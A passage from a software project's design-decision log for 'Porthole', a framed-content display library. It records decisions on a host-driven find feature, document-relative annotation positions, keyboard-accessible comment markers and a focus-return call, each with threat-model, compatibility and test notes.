  - `porthole/find.query`, host → frame, a **request**: `{ query, direction?: "next" | "prev" |
    "none", caseSensitive?: boolean }`, answered with `{ total, active, capped?: true, rect? }`:
    how many matches (at most `FIND_LIMITS.matches`, 1,000; `capped`: it stopped looking, there may
    be more), the current one from 1 (0 for none), and the current one's box in the frame's
    viewport once it was scrolled into view. A new query makes current the first match at or after
    the viewport's top (`prev`: the one before it); the same query with `next` or `prev` moves on
    from the current one by its place, wrapping; `none` keeps it. An empty query (or only spaces)
    clears and answers `{ total: 0, active: 0 }`. A query that a later query or a clear
    superseded before the shell ran it is answered with an error (`-32800`, "superseded by a later
    query"), which the host makes `"unsupported"` as it does any error (**Only the latest**,
    below).
  - `porthole/find.clear`, host → frame: highlights gone, query forgotten.
  - `porthole/find.handled { handled }`, host → frame: whether the host draws its own find bar.
  - `porthole/find.requested {}`, frame → host: the person pressed the shortcut (below).
  - `porthole/find.updated { total, active, capped? }`, frame → host: the matches changed while a
    query is shown (the content changed), at most once a second.
- **Matching** (`FIND_MATCH`, one pure function spliced into the runtime, unit-tested): over
  annotations' text index (`TEXT_INDEX`, moved out of the annotation runtime and spliced into both:
  the body's text nodes, without scripts, styles, noscript and templates; the same text and
  offsets as before, now read through built-ins captured before content runs, P129).
  Case-insensitive unless asked (`RegExp` with `iu`: Unicode simple case folding, offsets kept),
  loose about spacing as annotations' `squash` is (trimmed; a run of white space in the query
  matches any run in the text), every other character literal (no pattern syntax reaches the
  expression). A match counts only if it has a box (text that is drawn: not `display: none`, not
  a closed `<details>`). At most 1,000 kept, 10,000 looked at, a query of at most 256 code units
  (the host refuses longer, the shell cuts).
- **Drawing**: a layer of the shell's own, a closed shadow root over the content with the same
  forced inline style as annotations' layer (one constant, a test holds them equal), apart from
  it; a match is a light warm fill with a thin edge, the current one stronger with a ring (neither
  looks like a comment's yellow underline). Boxes from `Range.getClientRects`, only for matches in
  view, redrawn at each scroll and resize (an animation frame), and found again once a run of
  changes settles (150 ms quiet, at most a second late), the current match kept by its place. The
  current match is brought into view, centred, in its scrolling ancestors first (innermost first,
  `overflow` auto, scroll or overlay that overflows), then in the window; instantly. The selection
  is never touched (annotations would report it as the person's).
- **Only the latest** (`FIND_LATEST`, one pure function spliced into the runtime, unit-tested). A
  search is synchronous, and on a large page long (measured: 150-730 ms on a page of 30,000
  spans), so a bar that asks at every key queued a search per key (50 queries at once took 14-22
  s). A query that comes while none waits, and not within 16 ms of the end of the last one run, is
  run at once, answered before any content's listener could answer it, as before. Otherwise it
  waits for the next task, after the messages already queued; a later query supersedes it, and a
  clear drops it, each answering it with the superseded error at once. A burst is so at most two
  searches: the one running and the latest. What a waiting query will search is read from the
  host's message when it comes (each field once, as an own property) and kept as those values,
  never read from the message again (P129). The host sends only the latest of the queries asked
  while a frame loads, and answers the others `"unsupported"`.
- **Built-ins and insertion (P129, P130).** Every built-in the find runtime and the text index call
  once content may have run is captured before content runs and called only through `callOf`:
  `createRange`, `createTreeWalker` and the walker's `nextNode`, the `nodeType`, `localName`,
  `nodeValue`, `parentElement`, `body` and `documentElement` getters, `Range`'s `setStart`,
  `setEnd`, `collapse`, `comparePoint`, `startContainer` and boxes, `DOMRectList`'s and `DOMRect`'s
  getters, the sizes, `getComputedStyle` and `getPropertyValue`, `scrollBy`, the `style` getter and
  `cssText` accessors, the `className` and `nonce` setters, `Map`'s `set`/`get`/`has`, `RegExp` and
  its `exec`, the timers, `postMessage`, `MutationObserver.observe` and the `MutationRecord`
  getters, the `MessageEvent` `data`/`origin`/`source` getters, `KeyboardEvent`'s getters, and the
  platform's `preventDefault`. No live `.call`, `.apply` or `.bind`, no `Array`/`Object` prototype
  method (`map`, `concat`, `indexOf`, `push`, `for…of`, `Object.assign`) and no `Math` function:
  its lists are the shell's prototype-less ones (`listOf`, `pushTo`, also given to `FIND_MATCH`),
  its lookups and answers objects with no prototype. What it reads from the host's message (the
  event's fields, the request's own properties) is read once, and only a string, number or boolean
  is acted on; a box's numbers are read once and only numbers are used. The layer's nodes are made
  and inserted only through the shell's guarded methods, which step 3 wrapped before the find
  runtime runs (it is spliced after the guard and takes them then): `createElement` (A21 of
  [insertion-entry-points.md](insertion-entry-points.md)), `attachShadow` (A19), `appendChild`
  (A1), `replaceChildren` on an element and a shadow root (A2), and the `textContent` setter
  (A5). It inserts nothing into the content's own trees, and its inline styles go through CSSOM
  (`cssText`), not a `style` attribute.
- **The shortcut**: Cmd+F on Apple's platforms (`navigator.platform`, read before content runs),
  Ctrl+F elsewhere, no Alt or Shift (`FIND_SHORTCUT`, unit-tested; on a layout whose letters aren't
  Latin, the key in F's place). Read in a listener on the window as the key bubbles, after the
  page's own: only while the host said `handled`, only a trusted key, and only one the page didn't
  take (`defaultPrevented`: a page with a find of its own keeps its key). Then the shell cancels
  the browser's find and says `requested`. Otherwise the key is left alone: a host without its own
  bar keeps the browser's.
- **The host** (`display.find`): `query(query, { direction, caseSensitive })` resolves with the
  checked answer (its box clamped to the frame's viewport, P104) or `"unsupported"`: a config
  without `find`, an error (an older shell answers `-32601`, "isn't offered here"; the shell's own
  fallback now leaves `porthole/find.query` to the find runtime where it is declared), a malformed
  answer, or none within `FIND_LIMITS.timeoutMs` (3 s) of the frame running (asked before, the
  load's time too). A query too long, or options that aren't these, reject with a `TypeError`.
  `clear()`; `takeShortcut(take)` sends `handled`. The shortcut is kept and given to every frame
  the display runs. The query holds only for the content it was asked of: every new run (a
  `reload()`, a restart after the content navigated its frame away, so a new location) and other
  content (`setContent` with content that doesn't continue what was given; more of a streamed
  page does) forget it, answer what waits `"unsupported"` and, for other content, clear the frame
  running now. A new page is so never searched with the last one's query (not even unheard: the
  shell's scrolling and its layer would tell the page which of its words matched) unless the host
  asks again; the host clears its find bar then (ADOPTING).
  Events: `findRequested` (taken only while the host takes the shortcut and the platform says the
  page's focus is in the frame, or can't tell) and `findUpdated` (taken only while a query is
  shown); both checked (`parseFindReport`) and through the bridge's rate.
- **React**: the handle (`PortholeFrameHandle`, P118) adds `find(query, options)` and
  `clearFind()`: with no display running, `"unsupported"`, and the query is kept, with what the
  frame showed when it was asked (`findScopeOf`: the config, instance with its version,
  declaration, viewer and generation by value, the document, the content). A display made later
  that shows the same (the frame neared the screen again; the content continued) finds it again
  and tells `onFindUpdated`; any other (`sameFindScope` false: another source, document, version
  or config, a new generation, content that doesn't continue it) forgets it. A refused query is `onHostError`
  (kind `"find"`) and `"unsupported"`, never a rejection. `onFindRequested`, given, makes the
  frame's shortcut the host's (`takeShortcut(true)`); `onFindUpdated` hears updates.

**Why a capability, gated per config** (THREAT_MODEL §7). Find gives content no power: nothing it
can call, nothing of the host's it can read. But:
1. The query is the person's words, typed in the host's own UI, and it is posted into the content's
   realm, where the page can read it (each keystroke, for a bar that searches as the person
   types). A page with a way out (an MCP App's `connectDomains`, S5; egress a host opened; the
   runtime's `db` and other carriers, `mayPassOn`) can send what the person searched for to its
   author. A host opts in per config, knowing which displays may learn that.
2. The shell carries nothing the config doesn't declare (PRINCIPLE 4): a host that upgrades gets
   no new listener or message in its existing displays.
3. What the frame says unasked goes through the bridge, with a rate, as annotations' reports do.

**Accepted exposure.** The page can read every query the host sends it: the search runs in the
page's document, so the query is in the page's realm (and, without reading the message, the
shell's scrolling and its layer show the page which of its words matched). This was accepted by
the product owner, with hosts sending queries on a pause or Enter rather than at every key, which
limits what the page sees of the person's typing (ADOPTING).
Accepted by xxchan (product owner, Raft #proj-workspace:e56d96e4, message 3d68e461, 2026-11-04):
the page can read the queries sent to it; hosts send them on a pause or Enter, only while their
find bar is open.

**Threat.** No wall moves: no CSP, sandbox, `allow`, egress or storage changes, nothing secret
enters the frame, and annotations behave as before (the text index moved into a shared constant,
spliced in the same place, and now reads through captured built-ins, P129). New on the message
boundary:
- *What content learns*: the query, whether it is case-sensitive, each move (next, previous), when
  the bar opens and closes, and whether the host draws its own bar.
- *What content can say*: any count, any current match, any box inside its frame (clamped), and
  `updated` while a query is shown. All of it the content's word: a find bar's numbers, never a
  fact about the content. `requested` it can say at will, but the host takes it only with the
  page's focus in the frame (the web platform's focus guard: a press on the frame or a Tab put it
  there, P109). Without that rule a page could open the host's bar, which takes focus, while the
  person types in the host's composer, and their next keys would go into the bar, and so into the
  frame as queries. With the person already in the frame, the page has their keys anyway, and a bar
  opening moves the keyboard out of it. Negative control `find-requested-focus`.
- *What content can always do*: hide, cover or move the layer, change its words so the count
  changes, keep the key from the shell (its own `preventDefault`, as intended; or stopping the
  event, which leaves the browser's find to open), patch built-ins to reach the closed shadow root
  (as annotations' layer, P105), or make the search dear by its size (linear in its text, bounded
  by the limits above; found again at most once a second while it changes; in an opaque frame that
  shares the host's process that time is the host's too, as annotations' is, §5); a burst of
  queries costs at most two searches (**Only the latest**).

**Rejected.**
- The CSS Custom Highlight API (as P053 and P104 rejected it for marks): `CSS.highlights` is the
  content's registry, to read, clear or restyle; the shell's drawing must be its own.
- `window.find()` or the browser's find: non-standard or out of reach, no count, and it moves the
  selection, which annotations report as the person's.
- Always on, ungated: every display's page would get the person's search terms after an upgrade, a
  third-party MCP App's (S5) included.
- A find bar drawn in the frame: the content could cover or fake it; the host's own UI is the
  point.
- Taking Cmd+F wherever `find` is declared: a host without a bar of its own would lose the
  browser's find. And a notification only (no request): an older shell couldn't say it doesn't
  know it, and the host would wait out a timeout for every query.
- The host searching text the page sends it: a new channel for the page's words into the host's
  UI, and its word of its own text anyway.

**Not covered** (each a gap a host may hear about): text in open shadow roots, in a page's own
nested frames (P128) or in form fields' values, words in images or a canvas (the manual says to keep
them as text), and words split across elements with no space between in the text (a table's
cells: "foo bar" doesn't find `<td>foo</td><td>bar</td>`). Escape and Cmd+G in the frame are the
page's: the host's bar closes and moves on from its own UI.

**Tested** (written 2026-11-04, not yet run: the authoring machine runs no tests; run `pnpm check`,
`pnpm test:leak` on Chromium, WebKit and Firefox, and `pnpm --filter @botiverse/porthole
test:controls find-requested-focus` before merging). Unit, `test/find.test.ts`: the matching
(case, Unicode folding, spacing, literal syntax, no overlaps, the limits, `keep`, ten times the most
looked at), the shortcut rule, the host's checks (`parseFindResult`, `parseFindReport`,
`checkFindQuery`), only the latest query (`FIND_LATEST`: at once when nothing is queued, a burst
of fifty as two searches with the rest answered superseded, a clear dropping what waits, its
splice reading a request once), the shell (the runtime only where declared, beside annotations' with the text
index in both, a plain script, the built-ins taken before the message listener, no live call or
replaceable prototype method in the find runtime or the text index and the layer inserted through
the guarded methods (P129, P130), the same layer style, no Highlight API, the fallback leaving the
request alone), `createHost` over a stand-in
platform (asked once the frame ran, its own id only, the box clamped; `-32601`, malformed and no
answer are `"unsupported"`; nothing without `find`; an empty query clears; a query too long
rejects; the shortcut sent to every frame, `requested` only while taken and with the page's focus;
`updated` only while a query is shown; a reload, a restart after a navigation away and other
content forget the query, content continued keeps it; a query cleared before the frame ran
answers nothing; a query waiting when its frame stops is `"unsupported"` and never sent to the
next frame; of the queries asked while the frame loads only the latest is sent; a superseded
answer is `"unsupported"`; a destroyed display answers `"unsupported"`), the React handle's scope
(`findScopeOf`, `sameFindScope`: the same content again or continued, by value, versus another
generation, content, document, config, viewer, source or version), and the bridge (an event, a
refusal, the rate). `test/agreement.test.ts`: a case
with `find`, and Raft's shape with it. `test/react-ssr.test.ts`: the handle's and props' types.
Browser, `leak/find.spec.ts` (three engines): highlights in the closed layer, next and previous into
view (a scrolling box too), the box, case, clear; a change found again and told; a page's own query
message ignored; the shortcut the browser's until taken, then the host's, a page's own find keeping
it; and the hostile page's `requested` while the person types in the host's composer (the control's
probe, with its positive control: taken with the person in the frame).

**Revisit when** a host needs matches in open shadow roots or a page's own frames, the person's
Escape or Cmd+G in the frame should reach the host's bar, a host searches as the person types and
wants the page not to see each keystroke (debounce in the host first), or engines give a frame a
highlight registry content can't reach.

## P132 · 2026-11-05 · A mark's place in the document, and the document's scroll, beside its box in the viewport · Accepted

A host that lines its own UI up with marks beside a scrolling page (comment cards in a margin
next to the frame, each level with its passage) needs to know where every mark is, the ones
scrolled out of the frame included, and to keep that as the page scrolls. 0.14 gives it boxes in
the frame's viewport only, clamped to it (P104): a mark above or below the frame is a box of no
size on that edge, so its card can't be placed; and a box read before a scroll is wrong after it.
Such a host followed one mark (`track`, P112) and moved every card by as much as it moved, hid
the cards it knew no place for, and asked for every place again (a `show` that changed) when the
page stopped scrolling, every few hundred ms during a long scroll, when the followed mark left the
frame, and on a poll while nothing was placed: a message and a full re-anchoring per ask, and
cards missing until the answer.

**Decision.**
- **`documentRect`** on each attached result of `anchored`: the mark's box as the shell read it
  (before the host's clamp) plus how far the document was scrolled. It stays where it is as the
  document scrolls and says where an offscreen mark is.
- **`scroll`** (`{ x, y }`) on each `anchored` report: how far the document was scrolled as its
  boxes were read, one reading for every result in it. It is the top left of the document's root
  element (`<html>`) from the viewport's, negated, read with the DOM's own `getBoundingClientRect`
  taken before content runs, not `window.scrollX`/`scrollY` (a page can replace those). `rect` =
  `documentRect` − `scroll`, before the clamp. Its presence is how a host tells a shell that reports places in the document.
- **`tracked`** carries both too. The followed mark's box moves at every scroll of the document,
  in the frame or not, so its reports (one an animation frame at most, 60 a second the host takes,
  P112) are the document's scroll as it changes: a host places every mark it has a `documentRect`
  for from one report and the followed mark's scroll, and asks again only when the content changes
  (a `tracked` whose `documentRect` moved says the layout did, near that mark at least).
- No new message, method, option or rate: the existing reports carry two optional fields; the
  React binding passes them through `onAnnotation` unchanged.
- Rather than a scroll message of its own (a shell that posts the scroll at every frame while asked,
  with its own opt-in and its own rate): the host that needs the scroll already follows a mark, and
  each `tracked` is already a message per frame that moved; a second stream per frame would double
  that for no more information. Rather than reports pushed at every scroll for every mark: 500 marks
  a frame is a cost the shell and the bridge's rate can't carry; their places in the document don't
  change as it scrolls, so one report is enough.

**Compatibility.** Both fields are optional. An older shell sends neither and a host reads
`rect` as before; an older host drops fields it doesn't know (each report is rebuilt from known
fields, P053), so a newer shell's reports reach it as they did. A malformed `documentRect` or
`scroll` drops the whole report, as any malformed part does.

**Threat.** P104's clamp holds a page's boxes to its frame so it can't make the host place its UI
over the rest of the app. `documentRect` isn't clamped, because a clamp would erase what it is for:
a host that maps one onto its own page without clipping lets the page choose where that UI goes,
outside the frame too. Bounded by the checks every box gets (finite, within
`ANNOTATION_LIMITS.coordinate`, sizes not negative) and by the host's duty to clip what it draws
from them to the frame's box or to its own region beside the frame (THREAT_MODEL §6, ADOPTING);
`rect` stays clamped, so a host that reads only it is as before. The page learns nothing new (the
fields go from the frame to the host) and could already say any place inside its frame; where its
words are in its own document it knows anyway.

**Tested.** `test/annotate.test.ts` "places in the document (P132)": `parseScroll`; both fields
kept in `anchored` and `tracked`, rebuilt from known fields, an older shell's reports exactly as
before; a malformed one dropping the report; through `createHost`, each `rect` clamped and each
`documentRect` and `scroll` as the shell said. `leak/annotate.spec.ts` "every attached mark's place
in the document comes with the scroll it was read at…" (three engines): an offscreen mark's place
where the page measures it, its `rect` clamped; the followed mark's reports telling the scroll as
the document scrolls, its place unchanged, place less scroll where the page draws it; a page's
malformed place or scroll refused, a place far down its document taken as it said. No negative
control: nothing here is a defense; the bound is `parseRect`'s, which existing probes hold.

**Revisit when** a host needs places within a page's own scrolling box (a place relative to that
box, and its scroll), the scroll without following a mark (a page with no marks the host follows),
or a host draws from `documentRect` inside the frame's own area and wants Porthole to clip for it.

## P133 · 2026-11-06 · Markers are labelled buttons, a posted comment's sits at its paragraph's end, and reports say where the last line is · Accepted; amended by P134, P137

Amends P104 (its point 6, and its "Revisit when" on a keyboard inside the frame) and P105 (its
point 3, for posted text marks, and P2-B's click listener on each marker). Three follow-ups for
comment markers, from a host (Raft web):

- A marker can't be reached from the keyboard or named by assistive technology (P104 point 6
  chose that, and named this as what would reopen it).
- A marker beside the anchor's last line, in the gutter, sits between the lines of a paragraph
  someone is reading, up to the column's width from its words (P105 point 3 said so); the host
  wants it where the paragraph ends.
- A host that puts its own UI after a selection's last line has only the selection's whole box:
  `rect` ends at the widest line's right, not where the words end, and it is clamped.

**Decision.**

1. **A marker is a real button.** A `<button type="button">` with an explicit tab stop (`tabindex`:
   Safari's Tab otherwise skips one) and a name that says what it is: `aria-label` "3 comments on
   …", "1 comment on …", "Comment on …" for a count of 0, "Draft comment on …", with the mark's
   `anchor.label`. The layer is no longer `aria-hidden`: its marks and its outline are, so the
   markers are all assistive technology finds in it. A marker's styles take off what a browser
   gives a button, and it has a focus ring of its own. Markers go in the page's reading order
   (each finding reads where each mark starts, as `order` does), which is the Tab key's: after the
   page's own stops, since the layer is the document's last child. A marker that stays in its
   place isn't touched, and none moves while one has the focus.
2. **The existing path, from the keyboard.** Enter and Space make the button's own trusted click,
   which reaches the shell's first window listener as a pointer's does, retargeted to the layer. It
   has no click count and no point (0, 0, or the like), so the hit test can't place it: a trusted
   click with `detail` 0 is the focused marker's, read through the closed shadow root's
   `activeElement` by the platform's getter, kept before content runs, and otherwise goes on to the
   hit test as ever (assistive technology that clicks an element without focusing it is missed:
   see Revisit). `activated`, its `rect` (the marker's box), the
   host's id check and its gesture check are unchanged: a real key gives the host's page transient
   activation as a click does (as the HTML standard says for a key but Escape; unmeasured here, see
   Tested). While elements are picked a marker takes itself out of the Tab order (`tabindex` -1) and
   a click on one reports nothing, as the pointer's goes past it.
3. **Enter and Space are stopped as a press is**, in the window's first listener, read through
   kept getters, on all of keydown, keypress and keyup while their target is the layer: the content
   neither hears them nor cancels the click. Every other key stays the page's, as on a button of its
   own: Tab, Escape (which the shell's own picking and selecting hear after this), and the host's
   find shortcut. A repeat of either is cancelled: a key held down clicks once, where 30 clicks a
   second would spend the bridge's 120 a minute on one press.
4. **The focus stays while the page redraws.** A draw hit-tests places with the markers out of the
   display (P105), which loses a focused one, on every scroll. While one has the focus they only
   take no pointer (`pointer-events`, so the tests skip them): dearer for that time, as P105 measured
   (0.13 ms a marker per test), and only then. Nothing else in a draw touches a kept node.
5. **The focus brings a marker into view.** One out of view is outside the layer's box. A focused
   element scrolls its scrolling ancestors into view, and `overflow: hidden` is one, so the layer
   would have scrolled away from everything it draws: it clips now (`overflow: clip`, `hidden`
   where an engine lacks it, Safari before 16; the shared `LAYER_STYLE`, find's layer too). The
   shell scrolls the document instead, to centre the marker, with the `scrollBy` kept before content
   runs, as `focus(id)` does for a mark. The focus on a marker lights its words as the pointer does.
   Focus events between two markers don't leave the shadow root, so these listen there.
6. **A posted comment's marker sits at its paragraph's end.** A text anchor's, not a draft's: on
   the last line of the block its words end in, read from the anchor's end as far as a block inside
   it (a nested list's words are their own paragraph) and over only what is drawn, at most 256 text
   nodes, once for each finding (a range kept on the mark, so a draw reads one box). It takes P105's
   places on that line, after a new first one: just past the last word, where nothing follows that a
   marker could cover, which is what P105's gutter gave up for. Where the line leaves no room, the
   gutter, the frame's edge, compact and over the line's end as before. Those at one paragraph's end
   go together, in the order their words end.
7. **A draft's stays by its words**, as P105 places it: it is the person's comment being written on
   those words, beside a composer near them, and nothing else says which words those are. **An
   element's stays on its corner** (P104): it may have no text and no lines, and a pinned paragraph's
   marker is P119's. The light on the words, on hover and on focus, still ties a marker at a
   paragraph's end to the words it is for.
8. **`lastLineDocumentRect`** on `selected`, on each attached result of `anchored` and on `tracked`:
   the last line with words on it (the last client rect with a width: a triple click's empty box on
   the next block doesn't count), or an element's whole box, in the coordinates of `documentRect`:
   the box as the shell read it plus the `scroll` it was read at. **`selected` takes `scroll` too**,
   so it is `rect`'s equal: its viewport place is one less the other. `createHost` checks each as a
   box, clamps none (a clamp erases an offscreen line, and `rect` is P104's). No other field, method,
   option or rate. Follow-ups still go by `rect` and `order`: a line that moves inside an unmoved box
   isn't told, and comparing in document coordinates would tell a fixed mark at every scroll.
9. **The marker's own click listener goes**, and with it the control `marker-tap`. It was there
   only so WebKit would make a tap a click on a `div`: P105's P2-B measured that it did so for a
   button all along. The tap probes stay, under `marker-click`.

**Compatibility.** Every field is optional and only added. An older shell sends none, and a host
tests for `lastLineDocumentRect`; an older host drops them (each report is rebuilt from known
fields, P053). A malformed one drops the whole report, as any malformed part does. Markers change in
place for a host doing nothing: they move, and take the keyboard. `show`, `activated` and every
existing field are as they were. The shell is the content server's: upgrade that for all of it.

**Threat.** P104 refused the tab stop because the content controls that focus order. That stands,
and is accepted (THREAT_MODEL §7): the content can take the focus from a marker, keep a person from
one, draw a look-alike with a tab stop of its own, and tell that the person is on one. It gains no
power from that: a marker's press has no effect but `activated`, which it can fake within the host's
checks anyway; a made-up key or `click()` is no trusted click; and keys reach a marker only while
the frame has the focus, so P109's keyboard is untouched. The focus model P104 hoped for, one the
content can't steal, is rejected below: only the host's own UI can be that, and the host's list of
marks stays the way a keyboard can rely on. `activated` by keyboard is as fakeable and as guarded
as by pointer; ADOPTING's guard already takes no key. The name carries the page's own words
(`anchor.label`) to assistive technology, after the shell's own: a page can't change what kind of
thing it says this is, and those words reach the frame in `show` already. `lastLineDocumentRect`
re-opens what `documentRect` re-opened, no more: a host that draws from it without clipping lets the
page choose where (P132's duty, THREAT_MODEL §6). `rect` stays clamped. The page learns nothing new
from it (it goes from the frame to the host).

**Tested.** `test/annotate.test.ts` "the last line (P133)": kept in all three reports, rebuilt from
known fields; an older shell's selection exactly as before; a malformed one or a selection's
malformed scroll dropping the report; through `createHost`, `rect` clamped, the last line and the
scroll as the shell said. `leak/annotate.spec.ts` (three engines), written and not yet run (test runs
were paused where this was written, so everything measured above is reasoned from the standards and
the engines' sources and awaits CI): "a marker is a button the keyboard reaches…" (`marker-key`,
`marker-click`); "a marker out of view brings itself into view…"; "a posted comment's marker sits at
its paragraph's end…"; "a selection's and a mark's last line…" (`annotation-rect-clamp`, as P132's).
"text markers cover no word" now puts a draft in a line's middle: posted ones have no next word to
cover, so that is what control `marker-place` shows. Tests that clicked a posted marker on its
anchor's line now look on its paragraph's last line. New control `marker-key`.

**Rejected.**
- A focus model the content can't steal, inside the frame (P104's hope): the shell shares the realm,
  so nothing in the frame is out of a page's reach. Only the host's overlay could be, a tab stop per
  mark outside the frame, kept level with content it can't see into: that is the host's list again.
- `role="button"` on the `div`: every activation by hand (Enter on keydown, Space on keyup,
  nothing for assistive technology's own click), for nothing; "works with the existing path" is what
  a real button's trusted click gives.
- A click listener on the marker itself, to know the target without the focus: the window's first
  listener has to stop the click before it gets there, or the content hears it.
- Stopping every key on a marker: it would take Escape and Tab from a page's own handling, and the
  host's find shortcut, for no secret; what's stopped is what acts on a marker.
- A host's `label` on a mark for the name in the person's language: a new field in `show` and in
  what the page reads, not asked for yet (see Revisit).
- Moving the marker to the paragraph's end in the gutter always (P105's place on that line): it
  keeps the distance from the words that this is here to end.
- A marker at a picked paragraph's end too: an element anchor isn't always text, and P119 pins that
  marker on purpose.
- `documentRect` on `selected` as well: not asked for; `rect` and the last line place a host's UI.

**Revisit when** a host's UI isn't in English and its marker names should be (a host's `label` on a
mark, sent into the frame, the page reading it); an engine's or a screen reader's click on a marker
it didn't focus is missed, or reported as the marker that has the focus, so the wrong comment opens
(give the layer a way to learn its target); a right-to-left paragraph's
end should be on its left (P105's places aren't direction-aware either); paragraphs split by `<br>`
should count as many; or a host wants a picked paragraph's marker at its end.

## P134 · 2026-11-06 · The keyboard back on a marker after the host's card closes, and a marker's name without an element's tag · Accepted; amended by P135, P137

Amends P133 (its point 1, the name) and adds to P104's host API. Two follow-ups for comment markers,
from a host (Raft web): a person who pressed Enter on a marker reads the host's card, presses
Escape, and lands on the host's `<body>`, the marker's place in the Tab order lost, and an element
anchor's marker is read out as "1 comment on p Paragraph 3. Filler…", the tag and all.

**Decision.**

1. **`annotations.focusMark(id)`** (`porthole/annotate.focusMark`, `{ id }`; React: `focusMark(id)` on
   `PortholeFrameHandle`, as `clearSelection` is, since it is a moment and not a state). The name
   is `focus(id)`'s, for the mark's marker: `focus` scrolls to a mark and lights it, and moves no DOM
   focus. The shell moves the DOM focus to that mark's marker button, with the platform's `focus`
   kept before content runs and `preventScroll`: the focus listener P133 added lights the words and
   brings it into view, as for a Tab. **It is for the Esc path only** (widened the same day: a Tab past the view's ends closes it the same way, the same word, for the same reason; the shell doesn't change, and `THREAT_MODEL` §6 says so): after Escape closed the host's
   own view of that mark. Nothing else needs a host to move the keyboard into a frame, and P109 and
   §6 spend a good deal on keeping it out.
2. **No content, and nothing new back.** An id the host already sent in `show`; no report, no field,
   no rate. It is host to frame only, and kept for no later frame.
3. **No such marker, nothing happens.** No fault either: the mark may have gone with the card. The
   host sends nothing for an id with no shown mark or no marker; the shell does nothing for a mark
   with no marker now (orphaned, the page moved its words) or while elements are picked (markers step
   aside, P133). After a `show` it waits for the marks to be found, as `focus` does: a host commonly
   sends a new `show` as a card closes. Without `annotate` it throws, as every call does.
4. **The shell alone moves it, not the host's `display.focus()` first.** A marker's `focus()` from
   inside takes the frame's focus with it, as any page's does (P109, measured on all three), and
   the host doesn't know whether the frame still has the marker: moving the frame first would give
   the frame the keyboard for a marker that isn't there. So the focus guard sees the move as the
   frame's own, and rightly does nothing to a move from `<body>`. A host calls it once its card is
   closed. Still in a text field of the host's page, the guard undoes the move and counts it
   (`focusTaken`, Escape counting as typing), which can stop the display (P109).
5. **A marker's name is the words it is on, in quotes, with no tag**: `1 comment on "Paragraph 3.
   Filler…"`, `Draft comment on "…"`, and `1 comment` for a wordless element with nothing to say.
   Text anchors are quoted too, one form for one kind of button. `describe` gives an element's
   `anchor.label` its tag, and the host stores and shows that label, so it stays as it is, in the
   picking outline and in every report. The name is worked out from the anchor: an element's
   `TextQuoteSelector`, cut at the label's 40 characters with an ellipsis; with no quote (an image
   named by its `alt`) what follows the first space of the label; nothing else. No field, no message.
6. **The host's way to tell a key from a pointer is its own**: `document.activeElement` on the host's
   page, read as `activated` arrives. A marker's press by a pointer moves no focus (P105), so a click
   from outside the frame finds the frame not focused, and a key on a marker finds it focused. The
   host reads that itself: `activated` is unchanged, no new field. It is a hint, what the next section
   says of it holds, and Porthole does nothing with it.

**Compatibility.** An older shell ignores `focusMark` (it knows no such method), which is a call
that did nothing. `PortholeFrameHandle` gains a method, which only Porthole implements. `activated`,
`AnnotationAnchor` and everything stored are as they were. Names change in place on a host doing
nothing. The shell is the content server's: upgrade that.

**Threat.**
- `focusMark` gives the page nothing new. It reads the message in its own window and learns that a
  card closed just now, and which mark's, which it could tell from the focus moving anyway. It can
  take the focus straight back or spoil the move: failure is fine, and a host can't rely on it, as
  P133 says of markers. A page can make up the message with a `MessageEvent` naming the frame's
  parent as its source (the shell's listener checks those, not `isTrusted`, for every message here)
  and so focus a marker itself: a marker's press has no power but `activated`, which it can fake
  anyway. The key the person then presses is a trusted click on a marker, and as guarded.
- The move is through the kept `focus`, so a page that patched `HTMLElement.prototype.focus` isn't
  handed a marker from inside the closed root (control `marker-focus`, as P129 holds the guards).
- The name's quotes are punctuation, no bound: a page's words can hold a `"`. The kind of thing the
  name says it is stays first, the shell's, as in P133. An element's quote keeps what can't be seen,
  as its selector does (P105 cleans labels), and it is the text the page shows anyway, only read out.
- **The host's signal.** The page can't change what `document.activeElement` says on the host's
  page. That is all it gives: it says the focus is in the frame, not that a key was pressed or by
  whom. The page can forge `activated` while the person really is in the frame, and the signal
  doesn't stop that. The page can also make it true, with `focus()` on its own element from anywhere
  but a text field of the host's (P109 lets that be). And a pointer's click on a marker reads as a
  key if the person was already in the frame. So a host that moves the keyboard into its view on this
  signal takes the second exception to "takes no focus" that this decision adds (THREAT_MODEL §6,
  after P112's): a page can time a forged `activated` and put the person's next keys in that view.
  All three conditions are the host's: the signal read on its own page, focus only on a container
  that takes no input, and its own gate on every control there that can write, so a forged opening
  and the keys after it can't submit (and on the key handlers and shortcuts that can write while the
  focus is there, P137). Porthole can't do that for it.

**Tested.** `test/annotate.test.ts`: what `createHost` sends and for which ids, kept for no later
frame, the throw without `annotate`; the kept `focus` and no `tell` in the shell's; every name
(`MARKER_NAME`, spliced into the runtime as `MARKER_HIT` is, and run). `leak/annotate.spec.ts` (three
engines; written and not yet run: test runs were paused where this was written, so the behaviour of
engines above is reasoned from P109's and P105's measurements and awaits CI): "focusMark puts the
focus on that mark's marker…", from the host's `<body>` after a card's field went, with the frame the
host page's `activeElement`, nothing but `anchored` reported, Enter reporting that mark, and the
focus left where it was for an unknown id, no marker, an orphaned mark, words the page removed, and
picking; "focusMark right after a show…"; "a page that patched focus…" (new control `marker-focus`);
"a marker's name is the words it is on…" (Chromium, by its inspector). `leak/react.spec.ts`: "a ref's
focusMark…". Reports are found by what they say, and a control's own follow-up doesn't fail these.

**Rejected.**
- `keyboard: true` on `activated` (the first draft of this decision, from the click's `detail` 0):
  a field the page can forge with the rest of the report, to tell the host what it can read for itself
  from a place the page can't write to. Neither stops a forged `activated`.
- The host's `display.focus()` before the message: see point 4.
- An answer from the shell (did the marker take it?), for a host to fall back on: a new report for a
  moment where failing is fine.
- `focus(id)` also moving the DOM focus: `focus` is what a host's own list calls, and that keeps
  the keyboard in the host's list.
- A hole in the focus guard for this call: a window in which a frame's move from a text field
  passes as the host's, for a page to use, to save a host from closing its card first.
- Changing `describe`, or a new `words` field on an anchor: the first changes what hosts have stored
  and show, the second what they store and send back; neither is needed.

**Revisit when** a host needs to return focus somewhere other than after Escape; a host's card has a
reason to stay open while the keyboard goes back; or a platform's guard should take a host's own word
for a move into a frame it can't make itself.

## P135 · 2026-11-06 · A parked `focusMark` lands only while the focus is in the frame's document · Accepted; amended by P136, P137

Amends P134 (its points 3 and 4: a `focusMark` that waits, and the host's `display.focus()`).

**Context.** The shell parks `focusMark` while the marks are being found (`settling()`: about 150 ms
after a change of the content or a `show`, up to 1 s on a page that keeps changing, and for as long as
the content isn't in). It then landed in the anchor timer with nothing asked of the focus: nothing but
